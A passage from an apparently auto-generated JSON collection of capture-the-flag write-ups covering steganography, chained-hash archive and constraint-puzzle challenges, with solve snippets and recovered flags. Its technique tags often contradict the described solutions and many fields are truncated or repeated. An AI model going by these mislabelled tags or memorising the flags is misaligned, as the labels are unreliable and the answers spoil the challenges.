    "techniques": [
      "RSA",
      "LSB / Stego",
      "ELF / Binary RE",
      "Geolocation / OSINT"
    ],
    "summary": "> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and ",
    "objective": "> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that wire was never only what the eye can see. > > Flag format: BYPASS_CTF{...} Provided Resources: - `butterflyy.zip` (uploaded as `media_1798292357499_3074926f.zip`), containing: - `handout/i.png` (282,991 bytes) - `handout/am.png` (238,292 bytes) - `handout/a.png` (268,101 bytes) - `handout/good.png` (231,669 bytes) - `hand",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips. #### Tools Used - `unzip` — extracting the handout archive - `file` — verifying image format and dimensions - `exiftool` — checking image metadata - `binwalk` — checking for embedded/appended files - `strings` — inspecting printable byte sequences - `zs",
    "keySteps": [
      "1. Butter+Flyyy: - Points: 150 - Author: Jack Sparrow - Flag Format: `BYPASS_CTF{...}`",
      "Challenge Description: > The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke a",
      "Solution: #### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image ",
      "Stitch left-to-right into a single 1344x756 image: stitched = Image.new('RGB', (sum(im.width for im in imgs), imgs[0].height)) x = 0 for im in imgs: stitched.paste(im, (x, 0)) x += im.width stitched.save('stitched.png')",
      "Extract interleaved RGB LSB stream (row-major, MSB-first bit packing): im = np.array(stitched) bits = (im & 1).flatten() data = np.packbits(bits, bitorder='big').tobytes() off = data.find(b'BYPASS_CTF{') end = data.find(b'\\x00', off) print(f"
    ],
    "codeSnippet": "i.png: size=282991, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 20742), ('IEND', 0)], trailing=0\n   am.png: size=238292, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 41591), ('IEND', 0)], trailing=0\n   a.png: size=268101, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 5852), ('IEND', 0)], trailing=0\n   good.png: size=231669, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 34968), ('IEND', 0)], trailing=0\n   boy.png: size=300766, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 38517), ('IEND', 0)], trailing=0\n   Saved stitched.png: (1344, 756)",
    "takeaway": "2. Official Challenge Category for `Butter+Flyyy`: The original prompt included the title, point value (`150`), author (`Jack Sparrow`), and description, but not the official scoreboard category label (documented here as `Forensics / Steganography`). 5. Visual Assets / Screenshots for Official PDF: If desired for the final submission, you can embed the existing generated image `stitched.png` (saved in the conversation scratch directory) alongside the walkthrough.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Butter+Fly"
      }
    ],
    "markdown": "# Butter+Fly\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Geolocation / OSINT\n\n## Objective\n> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that wire was never only what the eye can see. > > Flag format: BYPASS_CTF{...} Provided Resources: - `butterflyy.zip` (uploaded as `media_1798292357499_3074926f.zip`), containing: - `handout/i.png` (282,991 bytes) - `handout/am.png` (238,292 bytes) - `handout/a.png` (268,101 bytes) - `handout/good.png` (231,669 bytes) - `hand\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips. #### Tools Used - `unzip` — extracting the handout archive - `file` — verifying image format and dimensions - `exiftool` — checking image metadata - `binwalk` — checking for embedded/appended files - `strings` — inspecting printable byte sequences - `zs\n\n## Key Steps\n1. 1. Butter+Flyyy: - Points: 150 - Author: Jack Sparrow - Flag Format: `BYPASS_CTF{...}`\n2. Challenge Description: > The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke a\n3. Solution: #### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image \n4. Stitch left-to-right into a single 1344x756 image: stitched = Image.new('RGB', (sum(im.width for im in imgs), imgs[0].height)) x = 0 for im in imgs: stitched.paste(im, (x, 0)) x += im.width stitched.save('stitched.png')\n5. Extract interleaved RGB LSB stream (row-major, MSB-first bit packing): im = np.array(stitched) bits = (im & 1).flatten() data = np.packbits(bits, bitorder='big').tobytes() off = data.find(b'BYPASS_CTF{') end = data.find(b'\\x00', off) print(f\n\n## Solve Script / Commands\n```python\ni.png: size=282991, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 20742), ('IEND', 0)], trailing=0\n   am.png: size=238292, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 41591), ('IEND', 0)], trailing=0\n   a.png: size=268101, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 5852), ('IEND', 0)], trailing=0\n   good.png: size=231669, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 34968), ('IEND', 0)], trailing=0\n   boy.png: size=300766, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 38517), ('IEND', 0)], trailing=0\n   Saved stitched.png: (1344, 756)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{YOu_GOt_FlaG}\n```\n\n## Takeaway\n2. Official Challenge Category for `Butter+Flyyy`: The original prompt included the title, point value (`150`), author (`Jack Sparrow`), and description, but not the official scoreboard category label (documented here as `Forensics / Steganography`). 5. Visual Assets / Screenshots for Official PDF: If desired for the final submission, you can embed the existing generated image `stitched.png` (saved in the conversation scratch directory) alongside the walkthrough.\n"
  },
  {
    "id": "miscellaneous-cordyceps-census-misc-200-pts-author-jesuskixd",
    "slug": "cordyceps-census-misc-200-pts-author-jesuskixd",
    "title": "Cordyceps Census (Misc, 200 pts, Author: jesuskixd)",
    "category": "Miscellaneous",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "DSP / Audio"
    ],
    "summary": "Approach-First Cryptographic & Algorithmic Pipeline Analysis: CSV Integrity Triage, Sudoku-Indexed Dispatch Recovery & 55-Stage Chained SHAKE256 Archive",
    "objective": "Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.",
    "triage": "Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:",
    "approach": "Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.",
    "keySteps": [
      "Approach-First Methodology & Threat Model: Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 b",
      "Source File Triage & Dataset Structure: Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF ",
      "Step-by-Step Technical Walkthrough: 4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cordyceps Census (Misc, 200 pts, Author: jesuskixd)"
      }
    ],
    "markdown": "# Cordyceps Census (Misc, 200 pts, Author: jesuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, DSP / Audio\n\n## Objective\nCordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.\n\n## Triage & Recon\nByte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:\n\n## Core Approach\nCordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.\n\n## Key Steps\n1. Approach-First Methodology & Threat Model: Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 b\n2. Source File Triage & Dataset Structure: Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF \n3. Step-by-Step Technical Walkthrough: 4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain.\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "miscellaneous-firefly-infected-trials",
    "slug": "firefly-infected-trials",
    "title": "Firefly Infected Trials",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "ELF / Binary RE"
    ],
    "summary": "- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: ",
    "objective": "- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: Solve `L01` and sequentially decrypt/solve `L02`–`L34` to recover the archive token, decrypt the `sealed_archive` (`Firefly Infected Trials.json`), then recover a GF(2) dispatch and solve 19 multi-case batches (`R01`–`R19`) to decrypt `R20` containing the final `BYPASS_CTF` flag. Provided Resources: - `Firefly_Infected_Trials.json` (310,588 bytes, `sha256: 9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa`)",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3. Set 2 (`R01`–`R20`): A 57-byte GF(2)-encoded dispatch (`CRC32=1603412823`) followed by 19 multi-case batches (38 puzzles) chained via `SHAKE256(\"IL\"  prev) + zlib`. `R20` decrypts to the flag. #### Tools Used - Python 3 (`base64`, `hashlib`, `hmac`, `heapq`, `itertools`, `json`, `math",
    "keySteps": [
      "Challenge Description: - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - O",
      "Solution: #### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypt"
    ],
    "codeSnippet": "Original Firefly_Infected_Trials.json untouched: sha256=9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa\nSet 1 verified: L02..L34 all 33 SHA-256 digests OK\nSealed archive verified: 245156 bytes, sha256=36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df\nSet 2 dispatch verified: DISPATCH-5046693F11014701A87C8C3F8CB592D3EEE7A8B38E13A2AA (CRC32=1603412823)\nSet 2 verified: R01..R20 all 20 SHAKE256+zlib records OK\nFINAL FLAG: BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}",
    "takeaway": "#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3. Set 2 (`R01`–`R20`): A 57-byte GF(2)-encoded dispatch (`CRC32=1603412823`) followed by 19 multi-case batches (38 puzzles) chained via `SHAKE256(\"IL\"  prev) + zlib`. `R20` decrypts to the flag. #### Tools Used - Python 3 (`base64`, `hashlib`, `hmac`, `heapq`, `itertools`, `json`, `math",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Infected Trials"
      }
    ],
    "markdown": "# Firefly Infected Trials\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, ELF / Binary RE\n\n## Objective\n- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: Solve `L01` and sequentially decrypt/solve `L02`–`L34` to recover the archive token, decrypt the `sealed_archive` (`Firefly Infected Trials.json`), then recover a GF(2) dispatch and solve 19 multi-case batches (`R01`–`R19`) to decrypt `R20` containing the final `BYPASS_CTF` flag. Provided Resources: - `Firefly_Infected_Trials.json` (310,588 bytes, `sha256: 9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa`)\n\n## Triage & Recon\nAnalyzed provided Miscellaneous artifacts.\n\n## Core Approach\n#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3. Set 2 (`R01`–`R20`): A 57-byte GF(2)-encoded dispatch (`CRC32=1603412823`) followed by 19 multi-case batches (38 puzzles) chained via `SHAKE256(\"IL\"  prev) + zlib`. `R20` decrypts to the flag. #### Tools Used - Python 3 (`base64`, `hashlib`, `hmac`, `heapq`, `itertools`, `json`, `math\n\n## Key Steps\n1. Challenge Description: - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - O\n2. Solution: #### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypt\n\n## Solve Script / Commands\n```python\nOriginal Firefly_Infected_Trials.json untouched: sha256=9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa\nSet 1 verified: L02..L34 all 33 SHA-256 digests OK\nSealed archive verified: 245156 bytes, sha256=36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df\nSet 2 dispatch verified: DISPATCH-5046693F11014701A87C8C3F8CB592D3EEE7A8B38E13A2AA (CRC32=1603412823)\nSet 2 verified: R01..R20 all 20 SHAKE256+zlib records OK\nFINAL FLAG: BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}\n```\n\n## Takeaway\n#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json)  u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3. Set 2 (`R01`–`R20`): A 57-byte GF(2)-encoded dispatch (`CRC32=1603412823`) followed by 19 multi-case batches (38 puzzles) chained via `SHAKE256(\"IL\"  prev) + zlib`. `R20` decrypts to the flag. #### Tools Used - Python 3 (`base64`, `hashlib`, `hmac`, `heapq`, `itertools`, `json`, `math\n"
  },
  {
    "id": "miscellaneous-residual-signal-misc-250-pts-author-devjr",
    "slug": "residual-signal-misc-250-pts-author-devjr",
    "title": "Residual Signal (Misc, 250 pts, Author: devjr)",
    "category": "Miscellaneous",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{DUSK_F4LLS_TW1CE}",
    "techniques": [
      "RSA",
      "DSP / Audio",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Web/Stego/DSP Forensics: Custom Scrollbar Asset Triage, Boustrophedon 2-LSB Extraction, 16-Track Tape Reassembly & 256-Point Hann STFT",
    "objective": "Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.",
    "triage": "Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGBA matrix in plain sight.\nDecoy Elimination: Static site bundles (/event-2612/*) and /confirm?low=init return standard UI/CTFd payloads without embedded steganographic headers or custom LSB channels, so analysis focuses exclusively on art_streak.png.",
    "approach": "Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.",
    "keySteps": [
      "Approach-First Methodology & Decoy Elimination: Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) ",
      "Web Triage & Decoy Elimination: Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGB",
      "Step-by-Step Technical Walkthrough: 4.1 Stage 1 — PNG tEXt Description & Rows y=0..127 Blue 2-LSB Ledger",
      "Visual Evidence & Multi-Stage Decode Diagram: Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture)."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture).\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Residual Signal (Misc, 250 pts, Author: devjr)"
      }
    ],
    "markdown": "# Residual Signal (Misc, 250 pts, Author: devjr)\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** RSA, DSP / Audio, LSB / Stego, Heap / ROP Pwn\n\n## Objective\nResidual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.\n\n## Triage & Recon\nCustom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGBA matrix in plain sight.\nDecoy Elimination: Static site bundles (/event-2612/*) and /confirm?low=init return standard UI/CTFd payloads without embedded steganographic headers or custom LSB channels, so analysis focuses exclusively on art_streak.png.\n\n## Core Approach\nResidual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.\n\n## Key Steps\n1. Approach-First Methodology & Decoy Elimination: Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) \n2. Web Triage & Decoy Elimination: Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGB\n3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — PNG tEXt Description & Rows y=0..127 Blue 2-LSB Ledger\n4. Visual Evidence & Multi-Stage Decode Diagram: Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture).\n\n## Verified Flag\n```text\nBYPASS_CTF{DUSK_F4LLS_TW1CE}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture).\nFigure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "miscellaneous-seraphite-headcount",
    "slug": "seraphite-headcount",
    "title": "Seraphite Headcount",
    "category": "Miscellaneous",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{n0_0n3_15_ju57_4_num83r}",
    "techniques": [
      "Miscellaneous"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for Seraphite Headcount.",
    "objective": "Recover the hidden dispatch and verify the final flag for Seraphite Headcount.",
    "triage": "Inspected challenge artifacts in Miscellaneous (seraphite headcount), identifying multi-layer structured records and verification hashes.",
    "approach": "=== CENSUS 0: BUNKROOM TABLE ===\nUnique solutions: 1\n2 4 1 5 3\n3 5 2 1 4\n1 3 5 4 2\n4 1 3 2 5\n5 2 4 3 1\n\n=== CENSUS 1: PROCESSION LINE ===\nUnique solutions: 1\nOrder: [5, 1, 2, 3, 4, 0, 6, 7]\n\n=== CENSUS 2: WITNESS GROUPS ===\nUnique solutions: 1\nAssignment: [1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0]\n\n=== NATIVE TOKEN ===\nAll census constraints: VERIFIED\nSHA256: 09515f1c3c5aa28218aafb219a984771dfd48db47",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of Seraphite Headcount.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Miscellaneous",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Seraphite Headcount"
      }
    ],
    "markdown": "# Seraphite Headcount\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Miscellaneous\n\n## Objective\nRecover the hidden dispatch and verify the final flag for Seraphite Headcount.\n\n## Triage & Recon\nInspected challenge artifacts in Miscellaneous (seraphite headcount), identifying multi-layer structured records and verification hashes.\n\n## Core Approach\n=== CENSUS 0: BUNKROOM TABLE ===\nUnique solutions: 1\n2 4 1 5 3\n3 5 2 1 4\n1 3 5 4 2\n4 1 3 2 5\n5 2 4 3 1\n\n=== CENSUS 1: PROCESSION LINE ===\nUnique solutions: 1\nOrder: [5, 1, 2, 3, 4, 0, 6, 7]\n\n=== CENSUS 2: WITNESS GROUPS ===\nUnique solutions: 1\nAssignment: [1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0]\n\n=== NATIVE TOKEN ===\nAll census constraints: VERIFIED\nSHA256: 09515f1c3c5aa28218aafb219a984771dfd48db47\n\n## Key Steps\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{n0_0n3_15_ju57_4_num83r}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of Seraphite Headcount.\n"
  },
  {
    "id": "miscellaneous-silver-lake-supply-run",
    "slug": "silver-lake-supply-run",
    "title": "Silver Lake Supply Run",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{0n3_m0r3_m1l3_83f0r3_d4wn}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "RANSAC",
      "Heap / ROP Pwn"
    ],
    "summary": "Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register",
